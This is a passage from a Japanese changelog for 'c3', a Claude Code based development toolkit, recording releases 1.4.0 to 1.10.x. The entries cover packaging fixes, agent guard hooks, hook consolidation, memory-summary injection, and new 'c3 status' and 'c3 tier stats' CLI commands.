v1.10.2 リリース直後の `c3_pip_test` での `c3 update --dry-run` 確認で、`.claude/memory/llm_summary.md` が wheel に混入し利用先環境の同名ファイルを上書きしていることを発見。配布元固有の LLM 要約（生成日時付きの作業状態スナップショット）が利用先に押し付けられる defect のため hotfix リリース。

### 修正

- `src/c3/_excludes.py` の `EXCLUDE_PATTERNS` に `memory/llm_summary.md` を追加
- `hatch_build.py` の `EXCLUDE_PATTERNS` にも同じく追加（3 ファイル同期グループの duplicate 必須箇所）
- `.gitignore` 側はもとから `.claude/memory/llm_summary.md` を除外しているため変更不要

### 補足

- 他の `memory/*` 個人状態ファイル（`patterns.json` / `agent-audit.log` / `consolidated_summary.md` / `promotion-candidates.md`）は v1.10.2 以前から既に除外されていたが、`llm_summary.md` だけ漏れていた
- 今回も `phased_release_with_hotfix` パターン通り、minor/patch リリース直後の `c3_pip_test` 確認で wheel 混入 defect を即発見できた

---

## [1.10.2] - 2026-05-11

### 概要

`planner` エージェントが出力する `plan-report-*.md` を機械検査する hook を導入し、planner 側にも検査ルール (R1〜R4) と自己チェックリストを明記する。過去 v1.1.0 / v1.4.0 / v1.10.0 で再発した plan-report 起因の defect（test-report writes 漏れ・reviewer ファイル名タイムスタンプ・`src/c3/_template/` 直接 writes・writes 衝突の順序付け不足）を planner 出力時点と PostToolUse 時点の二段で検出する。

**end user の wheel 挙動は version bump 以外不変**。`.dev/hooks/_planner_check.py` 本体は配布元限定（`.gitignore` + `_excludes.py` / `hatch_build.py` で配布除外）。配布物に入る差分は以下の 3 点:

- `c3/__init__.py` の `__version__` を `1.10.1` → `1.10.2`
- `.claude/agents/planner.md` に R1〜R4 の説明と自己チェックリストを追記
- `tests/hooks/test_planner_check.py` を新規追加（32 ケース）

### 追加（配布元限定）

| パス | 役割 | hook イベント | 動作 |
|---|---|---|---|
| `.dev/hooks/_planner_check.py` | `.claude/reports/plan-report-*.md` の YAML frontmatter を機械検査 | PostToolUse (Write/Edit) | R3 違反は exit 2 でブロック、R1 / R2 / R4 は stderr 警告のみ |

#### 検査ルール

- **R1 (tdd-develop writes 完備)** — `agent: tdd-develop` の task の `writes` に、(a) `tests/` で始まるテストファイルの具体的パス、(b) `.claude/reports/test-report-{任意}.md` の具体的パス、の両方を列挙する。glob (`*`) 入りは不可
- **R2 (reviewer ファイル名は task_id ベース)** — `code-reviewer` / `security-reviewer` の `writes` ファイル名にタイムスタンプ風パターン (`YYYYMMDD` / `YYYYMMDD-HHMMSS`) を含めない。task_id の数字 8 桁は前後の境界判定で誤検知回避
- **R3 (`src/c3/_template/` 直接 writes 禁止)** — どの task も `writes` に `src/c3/_template/` パスを含めない（hook が exit 2 でブロック）
- **R4 (writes 衝突 + depends_on 順序付け)** — 同一 `writes` パスを複数 task が宣言する場合は、後発 task の `depends_on` で先発 task を参照して推移閉包で順序付けする

### 配布物への変更

- `.claude/agents/planner.md`: 「自動検査対象（PostToolUse hook）」セクションを追加し、R1〜R4 の説明と planner 自己チェックリストを記述。`Tools & Constraints` にも違反防止を明記
- `tests/hooks/test_planner_check.py`: 32 ケース（R1 9 件 / R2 7 件 / R3 3 件 / R4 3 件 / OutOfScope 9 件 / 境界 1 件）。E2E で過去 v1.1.0 defect plan-report (`plan-report-20260502-000001.md`) で R3 ブロック発火を再確認、正常 plan で false-positive ゼロ

### 補足

- 新知見: PostToolUse hook の `exit 2` (block) は LLM の system reminder へ block error として surface される（`exit 0` + stderr の warning は surface されない）。これにより planner が違反 plan-report を書いた瞬間にコンテキストへフィードバックが返り、自己修正できる動線が成立
- `_template_guard.py` (PreToolUse) との二重防御: planner が plan-report に `src/c3/_template/` を書いた段階で `_planner_check.py` がブロックし、万一 plan-report が通っても tdd-develop 実行時に `_template_guard.py` が再度ブロックする

---

## [1.10.1] - 2026-05-11

### 概要

配布元リポジトリ専用の事故防止 hook 群を `.dev/hooks/` に追加。`src/c3/_template/` 直接編集の誤操作・3 ファイル同期グループ (`.gitignore` / `_excludes.py` / `hatch_build.py`) の漏れ・`pip install -e .` 再実行忘れによる version 同期漏れ（v1.4.0 / v1.10.0 で再発した defect）を構造的に予防する。

**end user の wheel 挙動は不変**（差分は version bump のみ）。これらの hook と登録は配布元のみで動作し、配布物には含まれない:

- `.dev/hooks/` は `.gitignore` 対象、`_excludes.py` / `hatch_build.py` の配布除外対象でもある
- 登録先 `.claude/settings.local.json` も同じく配布除外
- 配布物 wheel に入る差分: `c3/__init__.py` の `__version__` を `1.10.0` → `1.10.1`

### 追加（配布元限定）

| パス | 役割 | hook イベント | 動作 |
|---|---|---|---|
| `.dev/hooks/_template_guard.py` | `src/c3/_template/` 配下への Write/Edit を機械的にブロック | PreToolUse (Write/Edit) | exit 2 でブロック。`C3_TEMPLATE_GUARD_DISABLE=1` で緊急 bypass |
| `.dev/hooks/_sync_check.py` | 3 ファイル同期グループのいずれかを変更したら他 2 件の同期確認を促す | PostToolUse (Write/Edit) | stderr 警告のみ・ブロックしない |
| `.dev/hooks/_pip_reinstall_reminder.py` | `src/c3/__init__.py` / `pyproject.toml` 変更時に `pip install -e .` 再実行を促す | PostToolUse (Write/Edit) | stderr 警告のみ・ブロックしない |
| `CLAUDE.md` (リポジトリルート) | 配布元専用ルールの集約。Claude Code 起動時に system reminder へ自動注入される | — | gitignore 対象（`/CLAUDE.md` のリーディングスラッシュでルート限定 ignore） |

### テスト追加（配布物には未同梱）

`tests/hooks/` に上記 hook の単体テスト + 設定ポリシーの構造検証を追加（44 ケース、全 PASS）:

- `test_template_guard.py`: 12 ケース（ブロック条件・パス解決・bypass・例外耐性）
- `test_sync_check.py`: 13 ケース（warn / no-warn / never blocks）
- `test_pip_reinstall_reminder.py`: 13 ケース（同上）
- `test_settings_local_absolute_paths.py`: 4 ケース（`settings.local.json` の hook commands が `$CLAUDE_PROJECT_DIR` または OS 絶対パスのみであることを機械検証。過去 defect「相対パス hooks による settings 上書き」の構造的予防）

### リポジトリ運用変更

- `.claude/settings.local.json` を git tracking から除外（`git rm --cached` + `.gitignore` 追加）。理由: per-user / per-worktree のローカル設定として扱う方針を明確化。wheel への配布は `_excludes.py` / `hatch_build.py` で従来から既に除外されており、end user 影響なし
- `.gitignore` に `.dev/` / `/CLAUDE.md` / `.claude/settings.local.json` の 3 件を追加

### 補足

- v1.10.0 リリース時に `parallel_orchestra.__version__` が `1.9.0` のまま wheel に取り込まれた事象が発生（`pip install -e .` 未再実行が原因）。今回 `_pip_reinstall_reminder.py` を追加して再発防止
- 全 hook command は `$CLAUDE_PROJECT_DIR` または OS 絶対パスを使用。過去に相対パス hooks が `settings.json` を上書きする defect があり、`test_settings_local_absolute_paths.py` で構造的に予防

---

## [1.10.0] - 2026-05-10

### マイルストーン

短期間に F-001〜F-010 を実装した結果、フックが 13 本以上に増え、LLM が SKILL.md の手順を読み解いて正しく呼び出すための認知負荷が高まっていた。本リリースは **コードベースの機能を一切削らずに**「同一イベントで同時発火するフック」と「init-session で手動 2 回呼び出していた起動スクリプト」を統合することで、settings.json と LLM の負担を削減する内部リファクタリング。回帰テスト 812 passed / 3 skipped を維持しつつ、hook commands を 14 → 11 に削減。

### 内部リファクタリング

#### SessionStart 統合 + 自動発火

`clear_file_history.py` (47 行) / `enable_sandbox.py` (77 行) / `init_c3_db.py` (107 行) を **`session_start.py` 1 本に統合**。settings.json の SessionStart hook に登録して自動発火させ、`init-session` SKILL.md の Step 0（「2 回に分けて手動実行」指示）を完全削除。

- 各ハンドラ（`_run_clear_file_history` / `_run_enable_sandbox` / `_run_init_c3_db`）は独立して try/except でラップ。1 つが失敗しても他は実行
- `apply_schema()` / `SCHEMA_VERSION` / `FILE_HISTORY_DIR` / `FULL_SANDBOX_CONFIG` は test 互換性のため module レベルで公開
- 既存テスト 31 ケース（旧 3 ファイル分）を `tests/hooks/test_session_start.py` に統合し、orchestration テスト 4 件を追加

#### Stop Orchestrator 統合

`stop.py` + `consolidate_memory.py` の 2 本登録を `session_stop.py` 1 本に集約し、stdin 読み出し 1 回で順次実行する形に。

- `stop.py` に `run(payload)` 関数を抽出（`main()` は後方互換のため残す）
- `consolidate_memory.py` の `_full_sync_main()` から stdin 読み出しを切り離し、`run_sync(today=None)` を追加
- `_spawn_detached_llm()` で `consolidate_memory.py --llm-only <iso>` を subprocess 起動する仕組みは維持（ファイル名と CLI 仕様は不変）
- `tests/hooks/test_session_stop.py` を新規作成（7 ケース、stdin 一回読み・失敗隔離・E2E）

#### PostToolUse 統合

`validate_skill_change.py` (35 行) を `post_tool.py` に統合し、Write/Edit ごとに 2 hooks 同時発火していた構成を 1 hook に。

- `_check_skills_change()` を `post_tool.py` に追加（skills/ 警告は stdout、quality 警告は stderr の使い分けは現状維持）
- `tests/hooks/test_post_tool.py` に skills/ 通知テスト 5 件を追加（既存 15 + 新規 5 = 20 ケース）

### 削除

| ファイル | 行数 | 統合先 |
|---|---|---|
| `.claude/hooks/clear_file_history.py` | 47 | `session_start.py::_run_clear_file_history` |
| `.claude/hooks/enable_sandbox.py` | 77 | `session_start.py::_run_enable_sandbox` |
| `.claude/hooks/init_c3_db.py` | 107 | `session_start.py::_run_init_c3_db` + `apply_schema` |
| `.claude/hooks/validate_skill_change.py` | 35 | `post_tool.py::_check_skills_change` |
| `tests/hooks/test_clear_file_history.py` | 308 | `tests/hooks/test_session_start.py` |
| `tests/hooks/test_enable_sandbox.py` | 188 | 同上 |
| `tests/hooks/test_init_c3_db.py` | 271 | 同上 |
| `tests/test_clear_file_history.py` | 387 | 同上 |
| `tests/test_enable_sandbox.py` | 287 | 同上 |
| `tests/test_validate_skill_change.py` | 494 | `tests/hooks/test_post_tool.py` |
| `tests/test_sync_template_clear_file_history.py` | 48 | 不要（削除済み） |
| `tests/test_sync_validate_skill.py` | 108 | 不要（削除済み） |

### 追加

- `.claude/hooks/session_start.py` (約 240 行) — SessionStart 3 ハンドラ統合
- `.claude/hooks/session_stop.py` (約 90 行) — Stop hook orchestrator
- `tests/hooks/test_session_start.py` (24 ケース)
- `tests/hooks/test_session_stop.py` (7 ケース)

### 設定変更

`.claude/settings.json`:
- **PostToolUse**: Write/Edit ごとに 2 hooks → 1 hook
- **SessionStart**: `init_c3_db.py` → `session_start.py`
- **Stop**: `stop.py` + `consolidate_memory.py` → `session_stop.py`
- permissions allow リストから旧 4 ファイル分のエントリを削除（合計 8 行削減）

`.claude/skills/init-session/SKILL.md`:
- Step 0「初期化スクリプトを実行する」セクションを削除
- 概要に「SessionStart hook で session_start.py が自動実行される前提」と注記

### 数値で見る効果

| 指標 | 変更前 | 変更後 |
|---|---|---|
| settings.json hook commands | 14 | **11** |
| `.claude/hooks/` Python ファイル | 15 | **13** |
| init-session SKILL.md 手動初期化呼び出し | 2 回 | **0 回** |
| 全体テスト | 812 passed | **812 passed** |

### 設計判断

- **stop.py / consolidate_memory.py の本体は残す**: `consolidate_memory.py --llm-only` 子プロセス起動の互換維持と、リファクタリング影響範囲の最小化のため。`session_stop.py` は importlib で動的ロードして関数として呼び出す
- **session_start.py は単一ファイルに統合（A 案）**: 3 ハンドラ合計 230 行は単一ファイルで管理可能。orchestrator + サブモジュール構造（B 案）は過剰設計
- **enable_sandbox の `is_worktree()` ガードは維持**: worktree 内で settings.json を破壊しないための重要なガード。新コードでも継承

### スコープ外

- `consolidate_memory.py` (1093 行) の sync / LLM 部分への分割: 別タスク
- 手動呼び出し CLI (`record_tier_outcome.py` / `record_review_decision.py` / `review_hint_inject.py`) の自動発火化: より大きな設計変更が必要なため別タスク
- `_template/` の自動生成は `hatch_build.py` 経由で実施（手動同期不要）

### 関連コミット

- 単一 commit でリリース予定

---

## [1.9.0] - 2026-05-10

### マイルストーン

F-005（Tier 自動ルーティング）の効果計測手段として `c3 tier stats` サブコマンドを追加する minor リリース。F-005 は MVP 後に Phase 2-A（PO 経由 model 動的切替）/ 2-B（Haiku 失敗時 Sonnet 昇格）/ 2-C（過去類似タスクからの complexity 補正）が順次実装されていたが、実コードと社内ドキュメント `.claude/docs/c3追加予定機能リスト.md` のステータス記述に乖離があり、棚卸し時に誤認していた。本リリースで両方を解消。`tier_bandit` / `tier_recent_outcomes` テーブルの内容を表形式 + JSON で可視化し、学習進捗（合計 N/30 試行）/ 期待成功率 / 直近 outcome 履歴を C3 ユーザーが直接確認できる。

### 新機能

#### `c3 tier stats` サブコマンド

`src/c3/cli_tier.py` を新規追加し、`src/c3/cli.py` に登録。

```
c3 tier stats             # 全 complexity × tier の累積 + 直近 outcome を表形式表示
c3 tier stats --json      # 機械可読 JSON 出力
c3 tier stats --recent N  # 直近 outcome の表示件数（デフォルト 10）
```

表示内容:
- 学習データ収集状況（X / 30 試行 + uniform / thompson モード判定）
- Tier 別累積（complexity × tier × alpha / beta / trials / 期待成功率）
- 直近 outcome 履歴（時系列降順、success/failure ラベル）
- 学習データ記録チャネルの説明（dev-workflow フェーズ E の最終承認時のみ発火する設計）

F-003 `c3 status` の CLI パターンを踏襲し、SQLite 直接参照で <100ms の応答。`locate_c3_db()` で c3.db を自動解決、不在時はエラー終了。期待成功率は Beta 分布の期待値 `alpha / (alpha + beta)` で計算。

### 修正

#### `.claude/docs/c3追加予定機能リスト.md` の F-005 ステータス訂正

実コードでは Phase 2-A / 2-B / 2-C が完了していたが、ドキュメントは「完了（MVP）」のまま。これを「完了（Phase 2）」に更新し、各フェーズの実装履歴と関連コミットハッシュを議論履歴に追記。スコープ外記述を「実装済み (b)(c)、残課題は (a) 親 Claude Agent ツール経由の model 切替（公式 API 上不可能）と効果計測」に書き直し。

### 内部

- 新規テスト追加 **7 件**:
  - `TestTierStatsCli::test_stats_empty_db_shows_collecting_message`
  - `TestTierStatsCli::test_stats_with_bandit_data`
  - `TestTierStatsCli::test_stats_recent_outcomes_displayed`
  - `TestTierStatsCli::test_stats_recent_limit_respected`
  - `TestTierStatsCli::test_stats_json_output_structure`
  - `TestTierStatsCli::test_stats_db_missing_returns_error`
  - `TestTierStatsCli::test_stats_threshold_reached_switches_mode`
- 既存テスト全件 pass: **838 passed / 3 skipped / 0 failed**
- escalation 発動回数の集計は専用テーブルがないため今回は表示なし（将来 `tier_escalations` テーブル追加時に拡張余地）

### スコープ外

- F-005 (a) 親 Claude Agent ツール経由の model 動的切替: 公式 API 上不可能（変更なし）
- outcome 記録チャネル拡張（直接指示作業からの記録）: 慎重設計が必要なため保留
- F-004 Phase 3: 別タスク

### 関連コミット

- 単一 commit でリリース予定

---

## [1.8.0] - 2026-05-10

### マイルストーン

F-004（MemoryConsolidation 集約フック）の **消費側を完成** させる minor リリース。v1.7.0 までは `consolidated_summary.md` を毎セッション LLM コストを払って生成しながら、誰も読まない write-only ファイルになっていた。本リリースで Ruflo の MemoryConsolidation 設計意図どおり「auto-context-injection（次セッションで Claude が自動的にコンテキストとして読み込む）」を実装した。LLM 要約セクションだけを抽出した小ファイル `.claude/memory/llm_summary.md`（~3.6KB / ~900 tokens）を CLAUDE.md から @include することで、毎セッション開始時に直近 7 日のドメイン知見が自動注入される。

### 設計意図の出典

`.claude/docs/ruflo_research_result.md` セクション 2.5「C3 への適用判断」より:

> **MemoryConsolidation 相当の集約フック（最有力）**
> - 日次 `.tmp` を SessionStop フックでマージし、**信頼度スコア付きで `auto-memory/MEMORY.md` に統合**
> - embedding 不要で導入容易

C3 ではプロジェクトレベルでの常時注入として `.claude/CLAUDE.md` の @include 機構を採用（Ruflo の MEMORY.md 自動注入の C3 版）。

### 新機能

#### LLM 要約の auto-context-injection

`.claude/hooks/consolidate_memory.py` に消費側を実装:

- **新規定数**: `LLM_SUMMARY_PATH`（`.claude/memory/llm_summary.md`）/ `LLM_SUMMARY_PLACEHOLDER`
- **新規ヘルパー**:
  - `_ensure_llm_summary_placeholder()`: 初回 clone 後・LLM 未生成時に空のプレースホルダを書き出す（CLAUDE.md @include の前提を確保）
  - `_write_llm_summary_extract()`: `consolidated_summary.md` から `## LLM 要約` セクションだけを正規表現で抽出し、別ファイルにアトミック書き込み（tempfile + os.replace）
- **`_full_sync_main()` 改修**: 同期処理内でプレースホルダ確保（初回 clone 後の最初の Stop で作成される）
- **`_llm_only_main()` 改修**: LLM 要約完了後に `_write_llm_summary_extract()` を呼んで小ファイルに反映

`.claude/CLAUDE.md` の C3 Managed セクションに `@memory/llm_summary.md` を追加。`@rules/promoted/index.md` と同じ機構で毎セッション開始時に自動注入される。

#### サイズ最適化の判断

`consolidated_summary.md` 全体（~19KB / ~5000 tokens）を @include せず、LLM 要約セクションだけ（~3.6KB / ~900 tokens）に絞った理由:
- MVP セクション（行マージ）: ~10〜14KB の生データ。LLM 要約に既に吸収済みで重複（注入価値低）
- 昇格候補セクション: ~1KB。`rules/promoted/index.md` で既にカバー済み
- LLM 要約: ~4KB の distill 済最終形（注入価値高）

5x 削減でコンテキスト効率を保ちつつ、Claude が複数セッションを跨いだドメイン知見を持って次セッションを始められる。

### 内部

- 新規テスト追加 **8 件**（4 クラス）:
  - `TestLLMSummaryExtract` 4 件: 抽出ロジック / source 不在 / セクション不在 / 既存上書き
  - `TestLLMSummaryPlaceholder` 2 件: 不在時作成 / 既存非上書き
  - `TestFullSyncMainEnsuresPlaceholder` 1 件: `_full_sync_main` がプレースホルダ確保を呼ぶこと
  - `TestLLMOnlyMainExtractsLLMSummary` 1 件: `_llm_only_main` が抽出を呼ぶこと
- 既存テスト全件 pass: **831 passed / 3 skipped / 0 failed**
- `.claude/memory/llm_summary.md` は `.gitignore` に追加（machine-local 動的生成）

### 関連コミット

- 単一 commit でリリース予定

---

## [1.7.0] - 2026-05-10

### マイルストーン

session.tmp の引き継ぎバックログ更新メカニズムを再設計しつつ、Stop hook の体感ブロック時間を **5〜15 秒 → 76ms** に短縮する性能改善を入れた minor リリース。バックログ更新はセッション開始時の git log 照合（init-session Step 1.5）と dev-workflow フェーズ E のコミット直前確認の二重ネットで担保。Stop hook の LLM 要約はバックグラウンド子プロセスにデタッチ起動し、Windows でのコンソールウィンドウ可視化問題（`DETACHED_PROCESS` から `CREATE_NO_WINDOW` への切替）も同時に解消した。

### 新機能

#### 引き継ぎバックログ照合メカニズム

`## 残タスク` セクションには「dev-workflow が更新するフェーズ項目（A）」と「過去セッションから引き継いだ高レベルバックログ（B）」が混在している。種別 B には更新トリガーが存在せず、リリースで完了したタスクが `[ ]` のまま放置される問題があった。これを以下の二重ネットで解決:

- **`.claude/skills/init-session/SKILL.md`**: Step 1.5 を新設し、前回セッション以降の `git log --since` と残タスクをキーワード照合（`F-XXX` / `Phase X` / 機能名）。完了している可能性のあるタスクを Step 3 サマリで提示し、AskUserQuestion でユーザー承認時のみ `[x]` 化する。自動更新は誤検知防止のため行わない
- **`.claude/skills/dev-workflow/SKILL.md`**: フェーズ E（指摘なし時の承認 / 全許容完了）のコミット提案直前に共通ステップ「引き継ぎバックログの照合」を呼び出すよう変更。当セッションの作業内容と関連しうるバックログ項目を検索し、AskUserQuestion で更新確認する
- **`.claude/docs/taxonomy.md`**: `memory/` セクションの「ユーザーは原則として手動編集しない」記述を Hook と LLM の責務分担として明確化（Hook が骨格、LLM が内容更新）

### 性能改善

#### Stop hook の LLM 要約をバックグラウンドデタッチ実行

`.claude/hooks/consolidate_memory.py` の `claude CLI subprocess` 呼び出し（最大 60 秒タイムアウト）が Stop hook 内で同期実行されており、ユーザーの次プロンプト入力を 3〜15 秒間ブロックしていた。実装を以下に変更:

- `main()` を 2 モードに分割: 通常モード `_full_sync_main()` は同期処理（MVP 集約・promotion ログ・archive）のみ完了させて即 exit 0、LLM 要約は `--llm-only` 子プロセスとしてデタッチ起動
- 子プロセス側 `_llm_only_main()` は `.claude/state/consolidate_llm.lock` で多重起動を防ぎながら LLM 要約を生成し、`consolidated_summary.md` に追記
- 計測結果: Stop hook ブロック時間 **76 ms**（修正前 3〜15 秒）。LLM 要約は終始バックグラウンドで完了

### 修正

#### Windows でのコンソールウィンドウ可視化問題

デタッチ子プロセスが `DETACHED_PROCESS` フラグで起動されると、その子が `claude.exe`（console application）を呼ぶ際に Windows が新しいコンソールを自動割り当てし、ユーザーに「真っ黒な別ウィンドウ」が見えてしまう問題を修正:

- `_spawn_detached_llm()`: `DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP` → `CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP` に変更（前者は `CREATE_NO_WINDOW` と排他）
- `build_llm_summary_section()`: claude CLI subprocess に Windows 限定で `creationflags=CREATE_NO_WINDOW` を追加（保険的二重対策）
- macOS / Linux は `start_new_session=True` 分岐を維持。クロスプラットフォーム動作不変

### 内部

- 新規テスト追加 **23 件**:
  - `tests/skills/test_session_backlog_reconciliation.py` 8 件（init-session / dev-workflow / taxonomy 整合性検証）
  - `tests/hooks/test_consolidate_memory.py` 15 件（`_full_sync_main` / `_spawn_detached_llm` / lock / `_llm_only_main` / `_parse_today_arg` / `main` dispatch / Windows・Unix 両プラットフォーム subprocess flags）
- 既存テスト全件 pass: **823 passed / 3 skipped / 0 failed**
- `.claude/state/consolidate_llm.lock` は既存の `.gitignore` `.claude/state/*` ルールでカバー済み（追加除外不要）

### 関連コミット

- 単一 commit でリリース予定

---

## [1.5.2] - 2026-05-09

### マイルストーン

`planner.md` の **PO writes 衝突回避ルール** を実装の挙動に合わせて修正する patch リリース。c3_pip_test 環境で発生した昇格候補パターン `po_pre_setup_main_js_stub_avoidance` を契機に、`src/parallel_orchestra/manifest.py:463 _check_writes_conflicts` が **静的チェックで `depends_on` / `concurrency_group` を考慮しない**事実を確認。1.5.1 までの planner.md ルール 8 / 10 が「writes 重複は (a) まとめる / (b) `depends_on` で順序付け / (c) `concurrency_group` で同時実行を 1 に」と案内していたが、(b)(c) は **実際には dry-run を通らない** ため誤った指針だった。

### 修正

#### `.claude/agents/planner.md` のルール再整理

- **ルール 8 を書き換え**: 同一ファイルへの書き込みは (a) タスクをまとめる / (b) 1 タスク専属にする の 2 つに限られる。`depends_on` / `concurrency_group` では `_check_writes_conflicts` の静的検出を回避できない事実を明記。先行タスクで stub / placeholder を作って後発タスクで上書きする設計は **不可**（dry-run が落ちる）と明示。
- **ルール 9 を新設**: 統合ファイル（`main.js` のようなエントリポイント）は最後の wave 専属にする。先行 wave は各機能ファイル（`calc.js` / `currency.js` 等）のみを書き、最終 wave がそれらを import して統合する。
- **ルール 10 / 11 を整理**: タイムアウト 15 分制約を 11→10 に繰り上げ、`depends_on: []` 禁止を 9→11 に繰り下げ。連番に揃えた。
- **旧ルール 10 を削除**: 新ルール 8 と内容が完全重複していたため。
- `Tools & Constraints` の参照範囲を「ルール 1〜8」から「ルール 1〜11」に拡張。

### 背景

`src/parallel_orchestra/manifest.py:463 _check_writes_conflicts` の実装は単純に「同一パスを 2 タスク以上が `writes` に持つ」かだけを判定する設計（`depends_on` / `concurrency_group` を考慮しない）。これは衝突を **静的に検出して dry-run で落とす** ことで、並列実行時の破壊的競合を未然に防ぐためのガード。1.5.1 までのルールは実装と整合していなかった。

### 内部

- 既存テスト全件 pass: **770 passed / 3 skipped / 0 failed**（変更はドキュメントのみ、テスト追加なし）。

### 関連コミット

- 単一 commit でリリース予定

## [1.5.1] - 2026-05-09

### マイルストーン

`c3 po run-wave` の **非 TTY 環境（Claude Code 等のログ集約 UI 経由）** での進捗表示を改善する patch リリース。1.5.0 までは task ごとに 30 秒間隔で `[task-id] thinking... 73s` のような行が際限なく増え、6 並列だと 1 分で 12 行以上、Claude Code 側で `+63 lines` のように省略されて全タスクの状況が読み取れなかった。1.5.1 ではタスクごとの逐次ログを廃止し、wave 全体を 1 行にまとめた **サマリ行** を 30 秒間隔で 1 行ずつ出すよう変更した。

### 改善

#### 非 TTY 時のサマリ行表示

- `runner.py` に `_summary_loop` / `_format_summary_line` / `_resolve_summary_interval` を新設。30 秒ごとに wave 全体の状況を 1 行で stderr に出す:
  ```
  [summary] 6 tasks: 4 running (be-calc:120s, be-currency:90s, fe-base:75s, +1 more), 1 starting, 1 completed
  ```
- `_progress_watchdog` の非 TTY 分岐から `[task-id] starting up... / running... / thinking... Xs` の per-task print を削除（dashboard.update による state 管理は維持）。
- `_Dashboard.update()` を `enabled=False` でも state を保持するよう変更（summary loop が `snapshot_states()` を読むため）。render 通知 (`_dirty_event`) は引き続き enabled で gate。
- TTY 環境（既存の ANSI in-place dashboard）の挙動は変更なし。

### 設定

- env `C3_PO_SUMMARY_INTERVAL_SEC` で間隔を上書き可能（無効値・0 以下はデフォルト 30 秒に戻す）。

### 内部

- 新規テスト追加: `tests/parallel_orchestra/test_summary_loop.py` に 12 ケース（フォーマット 4 / 環境変数 4 / loop スレッド 3 / dashboard state 保持 1）。
- 全体: **770 passed / 3 skipped / 0 failed**（前回 758 + 12）。

### 関連コミット

- 単一 commit でリリース予定

## [1.5.0] - 2026-05-09

### マイルストーン

第 9 波として F-003（PO 並列処理の状況可視化）の Phase 2 を完成。Phase 1 で実装済みの `po_status` テーブル + heartbeat スレッド + `po-status` skill に対して、対話なしの即時実行 CLI **`c3 status`** を追加した。これにより cron / watch / シェルパイプから機械可読出力（`--json`）を経由した監視自動化が可能になり、`po-status` skill の DuckDB ATTACH 5〜10 秒遅延を解消した（SQLite 直接参照で <1 秒応答）。

### 追加（第 9 波）

#### F-003 Phase 2: `c3 status` ダッシュボード CLI

- `src/c3/cli_status.py` を新規作成（約 395 行）。引数なしで最新 session の active worktree を表形式表示。
- フラグ: `--session ID` / `--all` / `--state {starting,running,completed,failed,waiting}` / `--worktree GLOB` / `--watch` / `--interval SEC` / `--stale-threshold SEC` / `--no-stale` / `--limit N` / `--json` / `--verbose`。
- 種別ごとに ANSI 色: 緑=completed / 黄=running+stale / 赤=failed / シアン=running / グレー=starting/waiting。
- stale 検出: `last_heartbeat` が threshold 秒（デフォルト 90）超の running 行を `[STALE]` でハイライト。
- 失敗詳細: failed 行に `po_results.error_message` を結合（デフォルト 80 文字、`--verbose` で 500 文字）。
- `--watch` モード: ANSI 画面クリア + 30 秒間隔再描画。`KeyboardInterrupt` で exit 0。
- 出力: 表形式デフォルト、`--json` で `json.dumps(..., ensure_ascii=False, indent=2)`。
- 外部依存ゼロ: `rich` / `tabulate` を追加せず、`cli_doctor.py::_format` 同様の自前 ANSI 実装。

#### `fetch_po_results` の新設

- `src/parallel_orchestra/c3_db.py` に `fetch_po_results(session_id, *, db_path, status, limit)` を追加。
- 戻り値キー: session_id / worktree_id / task_id / status / started_at / completed_at / output_summary / error_message。
- `PRAGMA busy_timeout=5000` を冪等適用、エラー時は空リスト。

#### `src/c3/_terminal.py` 共通モジュール新設

- `supports_color()` / `strip_ansi()` / `sanitize_terminal_text()` の 3 関数を提供。
- `cli_doctor.py` の `_supports_color` をコピーで持っていた DRY 違反を解消。今後の `cli_*.py` でも再利用可能。

### 設計判断

- **テーブル表示は外部依存ゼロで自前実装**: C3 dependencies は最小（PyYAML / duckdb のみ）を維持。`cli_doctor.py::_format()` の前例があり 80 行未満で実装可能。`rich` / `tabulate` 依存追加は摩擦・体積負債が見合わない。
- **--watch モードは MVP に含める**: heartbeat 自体が 30 秒間隔なのでそれ未満は無駄。`time.sleep` + ANSI 画面クリア + `KeyboardInterrupt` で 20 行内。
- **デフォルトは最新 session のみ表示**: 引数なしで「いま何が動いてるか」が即わかる UX を優先。`--all` で全 session 横断。
- **失敗詳細は同じコマンドで取得**: `fetch_po_results` を新設して Python 側で結合。failed 調査時の DB 再アクセスを避ける。
- **CLI と skill の役割分離**: CLI は速度重視・自動化向け、skill は対話・複雑分析向けで併存。

### セキュリティ

- DB 由来テキスト（`current_step` / `error_message`）を端末に出す前に `sanitize_terminal_text` で ANSI / 制御文字をサニタイズ（`\x00-\x08\x0b\x0c\x0e-\x1f\x7f` を除去）[SR-INJ-003 対応]。
- `--interval` / `--stale-threshold` に下限クランプ（busy loop / 全 stale 誤検出を防止）[SR-V-001 対応]。
- SQL は全てプレースホルダ経由（SQL インジェクション対策）。

### 内部

- 新規テスト追加: `tests/test_cli_status.py` 8 ケース + `tests/parallel_orchestra/test_po_status_visibility.py` に `TestFetchPoResults` 3 ケース、計 11 ケース。
- DB 読み出し全パス（`fetch_po_results` / `_get_latest_session_id` / `_list_recent_sessions`）に `PRAGMA busy_timeout=5000` を設定（F-002 Phase 2-B 既知パターンの再発防止）。
- `_attach_error_messages` を failed 行のみに書き込むよう責務明確化（JSON 出力でキーの有無により failed/非 failed を判別可能に）。
- 全体: **758 passed / 3 skipped / 0 failed**（前回 747 + 11）。

### 注意（既存利用先への影響）

- `c3 status` は新サブコマンド追加のみで、既存 `c3 init` / `c3 update` / `c3 list` / `c3 doctor` / `c3 po` には影響なし。
- 既存 `po-status` skill との併存。skill / CLI どちらからも同じ DB を参照する read-only アクセスのため衝突しない（busy_timeout=5000 で対策済み）。
- `parallel_orchestra/__init__.py` の version は `importlib.metadata` で host package version を参照する仕組みのため、`pip install -e .` を実行すれば 1.5.0 に追随する。v1.4.0 リリース時に `pip install -e .` 漏れがあったため、リリース後の再インストールをチェックリストに追加。

### 関連コミット

- `cdc840e` feat(cli): F-003 Phase 2 c3 status ダッシュボード CLI を追加

## [1.4.0] - 2026-05-09

### マイルストーン

第 8 波として F-010（タスク種別 → エージェント編成 skill）の Phase 2 を完成。Phase 1 で実装済みの `task-routing` skill を **`/start` フローに自動統合** し、bug-fix / refactor / security-audit / docs といった軽量タスクで dev-workflow フェーズ A〜E のフルパスを回避できる経路を提供した。同時に dev-workflow フェーズ A-1（目的選択）と task-routing 5 種別の二重質問を解消し、UX 負債を 1 つ削減した。

### 追加（第 8 波）

#### F-010 Phase 2: task-routing skill を /start フローに自動統合

- `start/SKILL.md` に **Step 0.5「タスク種別の確認」** を新設。Step 0（レポート整理）と Step 1（開始地点選択）の間に挿入され、`/start` 起動時に必ずタスク種別が確定される。
